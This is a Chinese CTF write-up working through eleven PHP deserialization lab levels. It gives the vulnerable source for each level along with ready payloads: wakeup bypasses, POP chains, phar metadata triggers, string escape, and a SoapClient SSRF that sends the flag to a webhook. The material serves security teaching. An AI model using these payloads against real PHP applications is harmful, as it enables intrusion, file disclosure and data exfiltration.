---
title: PHP 反序列化靶场
categories:
  - 2026极客
  - Web
tags:
  - PHP
  - 反序列化
  - POP链
  - Phar
  - 字符串逃逸
description: web 中等
abbrlink: c4f1a7e2
date: 2026-12-31 21:30:00
---

<!-- more -->

## 1. 基础与靶场

- 类：有属性、有方法；实例化一个类就得到一个对象，`$this` 指当前对象
- 可以把一个对象赋值给另一个对象的属性，之后通过该属性就能调对方类里的属性或方法，POP 链就是靠这种对象之间的引用串起来的
- PHP 魔术方法触发时机：

| 方法 | 触发时机 | 作用 / 返回值 |
| --- | --- | --- |
| `__construct()` | 用 `new` 实例化对象时 | 构造函数，无返回值 |
| `__destruct()` | 对象引用数归零、被销毁或脚本结束时 | 析构函数，无参数无返回值 |
| `__sleep()` | `serialize()` 序列化之前 | 返回需要被序列化的属性名数组 |
| `__wakeup()` | `unserialize()` 反序列化时 | 对象重建后触发，无参数无返回值 |
| `__toString()` | 对象被当成字符串用（`echo` / `print` / 拼接）时 | 返回字符串 |
| `__invoke()` | 对象被当成函数调用 `$obj()` 时 | 返回调用结果 |
| `__clone()` | 用 `clone` 拷贝出一个新对象时 | 在新对象上执行，无返回值 |
| `__serialize()` | PHP 7.4+，`serialize()` 之前，优先于 `__sleep()` | 返回键值对数组 |
| `__unserialize()` | PHP 7.4+，`unserialize()` 时，优先于 `__wakeup()` | 接收 `__serialize()` 返回的数组 |

| 方法 | 触发时机 | 参数 | 返回值 |
| --- | --- | --- | --- |
| `__call()` | 调用不存在或不可访问的方法时 | `$name`, `$args` | 调用结果 |
| `__callStatic()` | 静态调用不存在或不可访问的方法时 | `$name`, `$args` | 调用结果 |
| `__get()` | 读取不存在或不可访问的属性时 | `$name` | 属性值 |
| `__set()` | 给不存在或不可访问的属性赋值时 | `$name`, `$value` | 无 |
| `__isset()` | 对不存在或不可访问的属性 `isset()` / `empty()` 时 | `$name` | bool |
| `__unset()` | 对不存在或不可访问的属性 `unset()` 时 | `$name` | 无 |

- 反序列化过程中自动触发的只有 `__wakeup()`（PHP 7.4+ 若定义了 `__unserialize()` 则走它），随后对象销毁时触发 `__destruct()`
- `__construct()` 在 `unserialize()` 时不会执行，所以 POP 链的入口通常是 `__destruct()` 或 `__wakeup()`
- `__toString()`、`__call()`、`__get()`、`__invoke()` 不会自己触发，要靠链上某个方法把对象当字符串或函数用、或读写它的不可见属性，属于链中的跳板
- `__sleep()` 只在 `serialize()` 时触发，不影响反序列化入口
- 靶场共 11 个点：un1–un11，入口 `http://120.76.159.54:8888/unN.php`
- 大多数关卡用 GET 参数 `tryhackme` 传序列化串；un7 用 `action` / `file` / `data`，un10 用 `mode` / `data` / `test_1` / `test_2`，un11 用 `data`
- 本机同时装了 PHP 5.5 和 8.3，靶机是老版本，构造 payload 用 5.5 更贴近；URL 里的 `+`、`%00`、`&` 等都要编码

## 2. 跳过 wakeup 读文件（un1）

- 源码：

```php
<?php
class SoFun{
  protected $file='index.php';
  function __destruct(){
    if(!empty($this->file)) {
      if(strchr($this-> file,"\\")===false &&  strchr($this->file, '/')===false)
        show_source(dirname (__FILE__).'/'.$this ->file);
      else
        die('Wrong filename.');
    }
  }
  function __wakeup(){
   $this-> file='index.php';
  }
}
if (!isset($_GET['tryhackme'])){
  show_source(__FILE__);
}
else{
  $a=$_GET['tryhackme'];
  echo $a;
  unserialize($a);
}
?>
<!--key in flag1.php-->
```

- 目标：让 `file` 为当前目录下的 `flag1.php`，`__destruct` 里的 `show_source` 会把它读出来
- 难点：反序列化后会触发 `__wakeup`，把 `file` 重新赋成 `index.php`
- 绕过：序列化串里表示对象属性个数的值大于真实属性个数时，PHP 会跳过 `__wakeup`
- 过滤里 `strchr($this->file, "\\")` 和 `strchr($this->file, '/')` 是检查路径分隔符，`flag1.php` 不含 `/` 和 `\`，直接通过
- `file` 是 protected，键名是 `\0*\0file`，共 7 字节；放进 URL 时把 `\0` 写成 `%00`
- 最终 payload：

```text
O:5:"SoFun":2:{s:7:"%00*%00file";s:9:"flag1.php";}
```

- 声明有 2 个属性但只给了 `file` 一个，`__wakeup` 不执行，`__destruct` 读到 `flag1.php`

![un1 读取 flag1.php](un1-flag.png)

`flag{lt_5_3@5y_t0_6yp@55_w@k34p}`

## 3. 加号绕过正则（un2）

- 源码：

```php
<?php
include "flag2.php";
class funny{
    function __wakeup(){
        global $flag;
        echo $flag;
    }
}
if (isset($_GET['tryhackme'])){
    $a = $_GET['tryhackme'];
    if(preg_match('/[oc]:\d+:/i', $a)){
        die("NONONO!");
    } else {
        unserialize($a);
    }
} else {
    show_source(__FILE__);
}
?>
```

- `funny::__wakeup` 直接输出 flag，只要反序列化出一个 `funny` 对象即可
- 正则 `/[oc]:\d+:/i` 拦截 `O:数字:` 或 `C:数字:` 形式
- 绕过：数字前放一个 `+`，`+5` 会被解析成正数 5，但 `\d+` 不匹配加号
- payload：`O:+5:"funny":0:{}`
- 第一次失败是因为 URL 里的 `+` 没有编码，PHP 收到的查询串把 `+` 当成了空格，变成 `O: 5`，反序列化报错

![un2 未编码的加号失败](un2-plus-raw.png)

- 把 `+` 编码成 `%2B` 后成功：

```text
tryhackme=O:%2B5%3A%22funny%22%3A0%3A%7B%7D
```

![un2 编码加号后拿到 flag](un2-flag.png)

`flag{p145_15_900d!}`

## 4. 引用绕过私有属性（un3）

- 源码：

```php
<?php
include "flag3.php";
class funny{
    private $password;
    public $verify;
    function __wakeup(){
        global $nobodyknow;
        global $flag;
        $this->password = $nobodyknow;
        if ($this->password === $this->verify){
            echo $flag;
        } else {
            echo "你不太行啊??!";
        }
    }
}
if (isset($_GET['tryhackme'])){
    $a = $_GET['tryhackme'];
    unserialize($a);
} else {
    show_source(__FILE__);
}
?>
```

- `__wakeup` 先把 `password` 赋成 `$nobodyknow`，再要求 `$this->password === $this->verify`
- 思路类似 C 语言指针：让 `verify` 引用 `password`，两者指向同一个变量，给 `password` 赋值时 `verify` 也跟着变
- `password` 是 private，在类外不能写 `$o->verify = &$o->password`，只能在序列化串内部建立引用
- `R:2` 表示引用第 2 个值：对象本身算第 1 个，`password` 的值是第 2 个
- payload：

```text
O:5:"funny":2:{s:15:"%00funny%00password";N;s:6:"verify";R:2;}
```

- `password` 的键名 `\0funny\0password` 共 15 字节，URL 里 `\0` 写成 `%00`
- `verify` 变成 `password` 的引用，`__wakeup` 执行 `$this->password = $nobodyknow` 后两个都等于 `$nobodyknow`，严格比较通过

![un3 引用绕过](un3-flag.png)

`flag{7r1p13_3q4@1s_is_9reat!}`

## 5. session 反序列化（un4）

- 两个文件配合，un4.php 负责写 session：

```php
<?php
// goto un42.php
ini_set('session.serialize_handler','php_serialize');
session_start();
if (isset($_GET['tryhackme'])){
    $_SESSION['tryhackme'] = $_GET['tryhackme'];
} else {
    show_source(__FILE__);
}
?>
```

- un42.php 负责读 session：

```php
<?php
include "flag4.php";
ini_set('session.serialize_handler','php');
session_start();
class funny{
    public $a;
    function __destruct(){
        global $flag;
        echo $flag;
    }
}
show_source(__FILE__);
?>
```

- 读写格式不一致：`php_serialize` 把整个 `$_SESSION` 序列化成一个数组字符串；`php` 格式是 `键名|序列化值`
- un4.php 写入时用 `php_serialize`，如果传入的值里带 `|`，这个 `|` 会被原样存进 session 文件
- un42.php 读取时切换成 `php` 处理器，解析器会把遇到的第一个 `|` 当分隔符，把 `|` 后面的内容当作 session 值去反序列化
- 传入 `|O:5:"funny":1:{s:1:"a";N;}`，un42 在 `|` 处截断，后面正好是一个 `funny` 对象
- `session_start` 结束后对象被销毁，触发 `funny::__destruct` 输出 flag
- 先访问 un4.php 写入：

![un4 写入 session](un4-set-session.png)

- 再访问 un42.php，带同一个 PHPSESSID：

![un4 触发 session 反序列化](un4-flag.png)

`flag{53ssi0n_4ns3r@lize_is_very_e@sy}`

## 6. S 十六进制转义绕过字符过滤（un5）

- 源码：

```php
<?php
include "flag5.php";
class funny{
    private $a;
    function __construct() {
        $this->a = "givemeflag";
    }
    function __destruct() {
        global $flag;
        if ($this->a === "givemeflag") {
            echo $flag;
        }
    }
}

if (isset($_GET['tryhackme']) && is_string($_GET['tryhackme'])){
$a = $_GET['tryhackme'];
for($i=0;$i<strlen($a);$i++)
{
    if (ord($a[$i]) < 32 || ord($a[$i]) > 126) {
        die("你到底行不行啊");
    }
}
unserialize($a);
} else {
    show_source(__FILE__);
}
?>
```

- 逐字节检查，只允许 ASCII 32–126 的可打印字符，null 字节直接拦掉
- private 属性 `a` 的键名是 `\0funny\0a`，含两个 null 字节，普通 `s:` 写法传不进去
- `unserialize` 支持大写 `S` 的转义字符串格式，双引号里的 `\xx` 会按十六进制转义
- 构造 `S:8:"\00funny\00a"`：声明长度 8，内容里的 `\00` 被解析成 null 字节，拼起来正好是 `\0funny\0a`；过滤时看到的是普通的 `\`、`0` 字符，能通过
- `unserialize` 不会调用 `__construct`，所以 `a` 必须显式赋成 `givemeflag`，否则默认是 null
- payload：

```text
O:5:"funny":1:{S:8:"\00funny\00a";s:10:"givemeflag";}
```

![un5 S 转义绕过](un5-flag.png)

`flag{7h3_61n@ry_5tr1n9_5_i5_int3r3sting}`

## 7. 数组回调调用方法（un6）

- 源码：

```php
<?php
include "flag6.php";
class funny{
    public function pyflag(){
        global $flag;
        echo $flag;
    }
}

if (isset($_GET['tryhackme']) && is_string($_GET['tryhackme'])){
$a = unserialize($_GET['tryhackme']);
$a();
} else {
    show_source(__FILE__);
}
?>
```

- 入口把反序列化结果直接当函数调用：`$a()`
- `funny` 里没有 `__invoke`，单独一个对象不能直接 `()` 调用
- PHP 里数组 `[对象, "方法名"]` 也是 callable，后面加 `()` 就能调用对象的方法
- 所以传入一个序列化数组，第 0 个元素是 `funny` 对象，第 1 个元素是方法名 `pyflag`
- payload：

```text
a:2:{i:0;O:5:"funny":0:{}i:1;s:6:"pyflag";}
```

![un6 数组调用方法](un6-flag.png)

`flag{Arr@y_c@11_1n5t@nc3_m3th0d}`

## 8. Phar 反序列化（un7）

- 源码：

```php
<?php
include "flag7.php";
class funny{
    function __destruct() {
        global $flag;
        echo $flag;
    }
}

show_source(__FILE__);
if (isset($_GET['action'])) {
    $a = $_GET['action'];
    if ($a === "check") {
        $b = $_GET['file'];
        if (file_exists($b) && !empty($b)) {
            echo "$b is exist!";
        }
    } else if ($a === "upload") {
        if (!is_dir("./upload")){
            mkdir("./upload");
        }
        $filename = "./upload/".rand(1, 10000).".txt";
        if (isset($_GET['data'])){
            file_put_contents($filename, base64_decode($_GET['data']));
            echo "Your file path:$filename";
        }
    }
}
?>
```

- 页面里没有 `unserialize` 入口，但有一个上传功能：`action=upload` 把 `data` 做 base64 解码后写到 `./upload/随机数.txt`
- 另一个功能 `action=check` 对 `file` 参数做 `file_exists($b)`，这就是触发点：`phar://` 协议访问 phar 文件时会解析其中的 metadata，触发反序列化
- 文件后缀是 `.txt` 不影响，`phar://` 不看后缀，只要求文件内容是合法的 phar 格式
- phar 文件结构：
  - stub：文件头部标识，固定以 `__HALT_COMPILER();` 结尾
  - manifest：压缩文件属性信息，metadata 以序列化字符串存储在这里，解析 phar 时自动对这个字段反序列化
  - contents：压缩文件内容
  - signature：文末签名
- 生成 phar 的脚本：

![un7 生成 phar 脚本](un7-phar-script.png)

```php
<?php
class funny {
}

// 关闭 phar 只读限制（必须在命令行用 -d phar.readonly=0 运行）
@unlink("exploit.phar");

$phar = new Phar("exploit.phar");
$phar->startBuffering();
$phar->addFromString("test.txt", "test");
$phar->setStub("<?php __HALT_COMPILER(); ?>");

$o = new funny();
$phar->setMetadata($o);
$phar->stopBuffering();
echo "[+] Phar文件生成成功: exploit.phar\n";
?>
```

- 执行：

![生成 phar 并转 base64](un7-phar-run.png)

```bash
php -d phar.readonly=0 mj.php
base64 -w 0 exploit.phar
```

- base64 结果里会有 `+`，直接用 HackBar 发会被当成空格，要先做 URL 编码；`-w 0` 表示不换行
- 先 `action=upload&data=<编码后的 base64>` 上传，响应会返回随机文件路径

![un7 上传 phar 到 txt](un7-upload.png)

- 中间有一次上传后返回的路径是 `./upload/7302.txt`，和后面 check 用的文件名不一样，导致 check 找不到文件

![un7 再次上传得到新文件名](un7-check-fail.png)

- 再 `action=check&file=phar://./upload/9065.txt` 触发 `file_exists`，对象销毁时 `funny::__destruct` 输出 flag
- 每次上传都是新的随机名，要用返回的最新路径

![un7 用 phar:// 触发](un7-flag.png)

`flag{pH4r_IS_4Unny!!}`

## 9. 三类的 POP 链（un8）

- 源码：

```php
<?php
include "flag8.php";

class a {
    public $object;

    public function resolve() {
        array_walk($this, function($fn, $prev){
            if ($fn[0] === "system" && $prev === "ls") {
                echo "Wow, you rce me! But I can't let you do this. There is the flag. Enjoy it:)\n";
                global $flag;
                echo $flag;
            }
        });
    }

    public function __destruct() {
        @$this->object->add();
    }

    public function __toString() {
        return $this->object->string;
    }
}

class b {
    protected $filename;

    protected function addMe() {
        return "Add Failed. Filename:".$this->filename;
    }

    public function __call($func, $args) {
        call_user_func([$this, $func."Me"], $args);
    }
}

class c {
    private $string;

    public function __construct($string) {
        $this->string = $string;
    }

    public function __get($name) {
        $var = $this->$name;
        $var[$name]();
    }
}

if (isset($_GET["tryhackme"])) {
    unserialize($_GET['tryhackme']);
} else {
    highlight_file(__FILE__);
}
```

- 目标：执行到 `a::resolve()`，`array_walk($this, ...)` 遍历当前对象的属性，`$fn` 是属性值，`$prev` 是属性名
- 当属性 `ls` 的值是 `['system']` 时，`$fn[0] === "system"` 且 `$prev === "ls"`，条件成立输出 flag
- 从入口反推整条链：
  - 入口只有 `unserialize`，脚本结束时对象销毁，从 `a::__destruct` 开始
  - `a::__destruct` 调 `$this->object->add()`：顶层 `a` 的 `object` 放 `b`，`b` 没有 `add` 方法 → 触发 `b::__call`
  - `b::__call` 执行 `call_user_func([$this, "addMe"])` → 调 `b::addMe`
  - `addMe` 返回 `"Add Failed. Filename:" . $this->filename`：把 `filename` 设成 `a` 对象，字符串拼接触发 `a::__toString`
  - `a::__toString` 返回 `$this->object->string`：让这个 `a` 的 `object` 指向 `c`；`c` 的 `string` 是 private，从 `a` 类作用域访问不到 → 触发 `c::__get('string')`
  - `c::__get` 里 `$var = $this->$name` 拿到 private `string`；`$var[$name]()` 即 `$var['string']()`
  - 把 `c->string` 设为 `['string' => [$a3, 'resolve']]`，调用数组 callable → 执行 `a3::resolve()`
  - `a3` 的 `ls` 为 `['system']`，`object` 随便给个数组，`array_walk` 就能命中条件
- 本地构造脚本（只保留属性；给 `b` 补构造函数是为了给 protected 的 `filename` 赋值，目标端反序列化不会调用构造函数）：

```php
<?php
class a {
    public $object;
    public $ls = ['system'];
}
class b {
    protected $filename;
    public function __construct($filename) {
        $this->filename = $filename;
    }
}
class c {
    private $string;
    public function __construct($string) {
        $this->string = $string;
    }
}

$a3 = new a();
$a3->object = [0];

$c = new c(['string' => [$a3, 'resolve']]);

$a2 = new a();
$a2->object = $c;

$b = new b($a2);

$a = new a();
$a->object = $b;

echo urlencode(serialize($a));
```

- 序列化里的 protected / private 键会自动带 `\0` 前缀，`urlencode` 后会变成 `%00`，直接发即可

![un8 源码与构造结果](un8-source-payload.png)

![un8 浏览器触发 POP 链](un8-flag.png)

`flag{i_am_flag8}`

## 10. SoapClient 原生类 SSRF（un9）

- 源码：

```php
<?php
// POST py=flag&url=yoururl to un92.php and you will get the flag
if (isset($_GET['tryhackme']) && is_string($_GET['tryhackme'])){
$a = unserialize($_GET['tryhackme']);
$a->pyflag();
} else {
    show_source(__FILE__);
}
?>
```

- 反序列化后立即调用 `$a->pyflag()`；目标 `un92.php` 要求 `REMOTE_ADDR` 必须是 `127.0.0.1`，从外网直接访问会提示 `REMOTE_ADDR must be 127.0.0.1`
- 利用 PHP 内置类 `SoapClient`：它有 `__call`，当调用不存在的方法 `pyflag()` 时触发，把调用包装成 HTTP POST 请求发往 `location` 指定的地址
- 请求由服务器自己发出，来源是 `127.0.0.1`，绕过 IP 检查；再用 `user_agent` 里的 CRLF 换行注入请求头，伪造请求体为 `py=flag&url=<webhook>`
- `un92.php` 收到 `py=flag` 后会把 flag 带到 `url` 上，webhook 就能收到
- 构造脚本：

```php
<?php
$target = "http://127.0.0.1/un92.php";
$post_data = "py=flag&url=https://webhook.site/你的ID";
$client = new SoapClient(null, array(
    'location' => $target,
    'uri' => "http://127.0.0.1/",
    'user_agent' => "Q\r\n" .
        "Content-Type: application/x-www-form-urlencoded\r\n" .
        "Content-Length: " . strlen($post_data) . "\r\n\r\n" .
        $post_data
));
echo urlencode(serialize($client));
```

![un9 构造 SoapClient](un9-script.png)

![un9 序列化结果](un9-serialize-output.png)

- 生成后 `urlencode`，放进 `tryhackme` 参数发送
- 踩坑记录：
  - **PHP 版本差异**：本机 PHP 8.3 把 `uri`、`location` 序列化成 `SoapClient` 的私有属性，键名带 `\0SoapClient\0` 前缀；靶机是 PHP 5.5，这两个属性是公开的、不带前缀。直接从 8.3 生成会报 `Error finding "uri" property`。解决：手工改成 5.5 的序列化格式（去掉 `\0SoapClient\0` 前缀并改长度），或者直接用 PHP 5.5 生成
  - **端口映射**：靶场对外是 8888，容器内部是 80；`location` 要写 `http://127.0.0.1/un92.php`（80 端口），写 `:8888` 会报 `Could not connect to host`
  - 目标地址是内网回环，不能写自己的外网 IP；`un92.php` 只认 `127.0.0.1`

![un9 PHP 版本与端口踩坑](un9-pitfalls.png)

- webhook 收到带 flag 的回调：

![un9 webhook 收到 flag](un9-webhook-flag.png)

`flag{50@p_15_44nny_d0_yo4_know}`

## 11. 字符串逃逸与 POP（un10）

- 源码：

```php
<?php
include("flag10.php");

class a {
    public $test_1;
    public $string;
    public $test_2;

    public function __construct($test_1, $string, $test_2) {
        $this->test_1 = $test_1;
        $this->string = $string;
        $this->test_2 = $test_2;
    }

    public static function filePutStr ($string) {
        return str_replace("\0*\0", "00*00", $string);
    }

    public static function fileGetStr ($string) {
        return str_replace("00*00", "\0*\0", $string);
    }

    public function __wakeup() {
        $string = str_replace("1", "2", $this->string);
        if ($string == 1) {
            echo "Egg!!!";
        } else {
            echo "No egg, but you can get the flag!";
        }
    }
}

class b {
    public $a;
    protected $function;

    public function __toString() {
        if (is_string($this->a)) {
            return $this->a;
        } else if (is_callable($this->a)) {
            return call_user_func($this->a);
        } else {
            return "nope";
        }
    }

    public function fly() {
        if ($this->function) {
            global $flag;
            echo $flag;
        }
        return "nope";
    }
}

if ($_GET["mode"] == "ser" && isset($_GET["data"])) {
    if (!is_dir("./tmp")) {
        @mkdir("./tmp");
    }

    if (preg_match("/(fly)|(S)/", $_GET["data"])) {
        die("Don't hack me, please~");
    } else {
        $a = new a($_GET['test_1'], $_GET["data"], $_GET["test_2"]);
        $data = a::filePutStr(serialize($a));
        file_put_contents("./tmp/".md5($_SERVER["REMOTE_ADDR"]), $data);
    }

} else if ($_GET["mode"] == "unser") {
    $data = file_get_contents("./tmp/".md5($_SERVER["REMOTE_ADDR"]));
    $data = a::fileGetStr($data);
    unserialize($data);
} else {
    highlight_file(__FILE__);
}
?>
```

- 分两个请求：`mode=ser` 把序列化结果写到 `./tmp/md5(REMOTE_ADDR)`；`mode=unser` 读文件再反序列化
- 写入时 `filePutStr` 把 `\0*\0` 换成 `00*00`，3 字节变成 5 字节；读取时 `fileGetStr` 把 `00*00` 换回 `\0*\0`，5 字节变成 3 字节；序列化串里的声明长度不会跟着变，于是产生字符串逃逸
- 过滤只检查 `data` 参数：`/(fly)|(S)/` 拦 `fly` 和大小写敏感的 `S`；`test_2` 不检查，所以把 `fly` 放在 `test_2` 里
- 目标链：
  - `a::__wakeup` 执行 `str_replace("1", "2", $this->string)`；如果 `$this->string` 是一个 `b` 对象，`str_replace` 会把它转字符串，触发 `b::__toString`
  - `b::__toString` 检查 `$this->a`：`is_string` 直接返回；`is_callable` 就 `call_user_func($this->a)`
  - 让 `b->a = [对象b2, "fly"]`，`call_user_func` 调用 `b2::fly()`
  - `b::fly` 里只要 `$this->function` 为真就输出 flag，所以 `function` 设成 `1`
  - 一开始想用闭包 `$this->a = function(){ return $this->fly(); }`，但闭包不能被序列化，只能改成数组调用
  - 自引用问题：如果 callable 里的对象就是外层 `b` 自己，序列化会出现 `r:N` 引用；逃逸导致解析边界移动时引用会乱套，所以用两个独立的 `b` 对象，`b2` 只给 `function=1`，外层 `b` 的 `a` 指向它
- 过滤与逃逸构造：
  - `data` 填 `00*00` 重复 12 次；序列化时 `string` 声明长度是 60，读取替换后实际只剩 36 字节，解析器按 60 字节继续往后读，吞掉后面的 `";s:6:"test_2";s:130:"12`
  - 第 60 字节正好停在 `test_2` 值的开头 `12`，下一个字符是 `"`，字符串在这里闭合
  - 后面的 `;s:6:"string";O:1:"b":2:{...}` 被当成 `a` 的又一个属性；同名属性后读覆盖先读，原来的 `string` 就被替换成了 `b` 对象
  - `test_2` 的值写成 `12";s:6:"string";O:1:"b":2:{...}"`，其中 protected 的 `function` 键名是 `\0*\0function`，URL 里用 `%00*%00function`
  - 反序列化最后会因为多余字符报错返回 false，但 `__wakeup` 已经执行完，flag 已输出，不影响结果
- 本地构造脚本：

```php
<?php
class a {
    public $test_1;
    public $string;
    public $test_2;
    public function __construct($test_1, $string, $test_2) {
        $this->test_1 = $test_1;
        $this->string = $string;
        $this->test_2 = $test_2;
    }
}
class b {
    public $a;
    protected $function;
    public function __construct($y) {
        $this->function = $y;
    }
}

// callable 必须是 [对象, 方法名]，字符串 'b3' 会被当成类名去调静态方法 fly
// 用 new b(1) 造真对象作为 callable 的第一个元素；再单独 new 一个外层 b，避免 r:N 自引用
$inner = new b(1);
$b3 = new b(1);
$b3->a = [$inner, 'fly'];

$a3 = new a(1, str_repeat("00*00", 12), $b3);
echo serialize($a3);
```

![un10 本地构造脚本](un10-builder.png)

- 初始序列化结果（还没做逃逸，`test_2` 里直接是 `b` 对象）：

![un10 初始序列化](un10-serialize-initial.png)

- 发送的 URL 参数：

```text
mode=ser
test_1=X
data=00*00 重复 12 次
test_2=12";s:6:"string";O:1:"b":2:{s:1:"a";a:2:{i:0;O:1:"b":2:{s:1:"a";N;s:11:"\0*\0function";i:1;}i:1;s:3:"fly";}s:11:"\0*\0function";i:1;}"
```

- 先把 `test_2` 里的 `\0` 写成 `%00`，`mode=ser` 提交保存；再用 `mode=unser` 触发读取

![un10 触发后拿到 flag](un10-flag.png)

`flag{php_UN5eri4liz3e_escape_1s_FUNNY!!!}`

## 12. 同名属性覆盖提前析构（un11）

- 源码：

```php
<?php
include "flag11.php";
error_reporting(0);

class Flag{
        static public $flag;
        function __wakeup(){
            global $flag;
            self::$flag = $flag;
        }
        static function run($get){
            if(run::$key != run::$re){
                exit(unserialize($get)->run());
            }else{
                die('flag -> '.self::$flag);
            }
        }
}

class get{

    function __construct(&$th1s){
        $th1s->__class__ = Flag::$flag;
    }
    function run(){
        global $__run__;
        ob_start();
        echo $__run__;
    }
}

class run{

    static public $key = 'you never know~';
    static public $re = 'guess???';

    function __destruct(){

        if(Flag::$flag == ''){
            exit();
        }
        usort($this->__function__ = array($this,$this->__function__),function($self,$func){return lcg_value() <= extract($self) ? new $self($func) : call_user_func($self);});
        global $__run__;
        $__run__ = (string)$this->__class__;
        ob_end_clean();
    }

}

if(isset($_REQUEST['data'])){
    Flag::run($_REQUEST['data']);
}else{
    highlight_file(__FILE__);
}
?>
```

![un11 页面源码](un11-source.png)

- 入口：`Flag::run($_REQUEST['data'])`；`run::$key` 和 `run::$re` 两个静态属性固定不相等，走 `exit(unserialize($get)->run())`
- 目的：让 `$__run__` 带上 flag，再由 `get::run` 输出
  - `get::run` 执行 `ob_start(); echo $__run__;`
  - `run::__destruct` 里 `$__run__ = (string)$this->__class__;`，所以 `run` 对象的 `__class__` 要是 flag
  - `get::__construct(&$th1s)` 会把传入对象的 `__class__` 赋成 `Flag::$flag`，这是唯一给 `__class__` 写 flag 的地方
  - `Flag::$flag` 靠 `Flag::__wakeup` 设置：反序列化一个 `Flag` 对象时把全局 `$flag` 赋给静态属性
- 构造思路：

![un11 源码批注](un11-analysis.png)

- 触发 `get::__construct`：
  - 当 `new get($func)` 被调用时，`$func` 是 `run` 对象，构造函数里的引用参数会执行 `$func->__class__ = Flag::$flag`
  - 这个 `new get($func)` 在 `run::__destruct` 的 `usort` 回调里：`return lcg_value() <= extract($self) ? new $self($func) : call_user_func($self);`
  - `usort` 排序 `array($this, $this->__function__)`，两个元素时回调的 `$self` 是 `__function__` 数组，`$func` 是 `$this`（也就是 `run` 对象）
  - `extract($self)` 的返回值是成功提取的变量个数；`lcg_value()` 是 0–1 的随机数，只要数组里有至少一个键，返回值就大于它，三元表达式走 `new $self($func)` 分支
  - 关键点：`$self` 既要让 `extract` 能当数组处理，又要在 `new $self` 时变成字符串 `get`。把数组写成 `['self' => 'get']`，`extract` 会把 `$self` 覆盖成字符串 `get`，同时返回 1；于是 `new $self($func)` 变成 `new get($run对象)`
  - 然后 `$__run__ = (string)$this->__class__` 得到 flag；`ob_end_clean()` 清空的是当前缓冲区，不影响后面 `get::run` 自己新开的输出缓冲
- 触发 `run::__destruct` 的时机：
  - 直接序列化一个 `get` 对象，`__class__` 里放 `run` 对象，`unserialize(...)->run()` 时 `run` 对象作为 `get` 的属性还活着，要等 `run()` 执行完脚本结束才析构，来不及
  - 手动制造同名属性：在 `get` 对象里写两个同名的 `__final__` 属性，第一个值是 `run` 对象，第二个值是 `"Q"`
  - PHP 对象属性表是键值对，同名键只能存一个值；反序列化先放入 `run` 对象，再解析第二个 `__final__` 时覆盖掉第一个，`run` 对象引用计数归零，提前在 `unserialize` 阶段就析构
  - `Flag` 对象要作为 `run` 的属性一起嵌套进去，这样 `run` 对象解析完成时 `Flag::__wakeup` 已经执行，`run::__destruct` 里的 `Flag::$flag == ''` 判断不会直接退出
- 初始序列化串（直接 `serialize` 出来的，只有一个 `__final__`）：

![un11 初始 payload](un11-builder.png)

```text
O:3:"get":1:{s:9:"__final__";O:3:"run":3:{s:12:"__function__";a:1:{s:4:"self";s:3:"get";}s:9:"__class__";N;s:8:"__flag__";O:4:"Flag":0:{}}}
```

![un11 初始序列化](un11-payload-initial.png)

- 手动加同名 `__final__`，把对象个数从 1 改成 2：

```text
O:3:"get":2:{s:9:"__final__";O:3:"run":3:{s:12:"__function__";a:1:{s:4:"self";s:3:"get";}s:9:"__class__";N;s:8:"__flag__";O:4:"Flag":0:{}}s:9:"__final__";s:1:"Q";}
```

![un11 修改后的 payload](un11-payload-final.png)

- 对 payload 做 `urlencode` 后通过 `data` 提交，`run` 在反序列化过程中提前析构，把 flag 赋给 `__run__`，随后 `get::run` 输出

![un11 拿到 flag](un11-flag.png)

`flag{Unkn0wn_m3th0d_t0_6yp@55_15_4@nt@5y}`
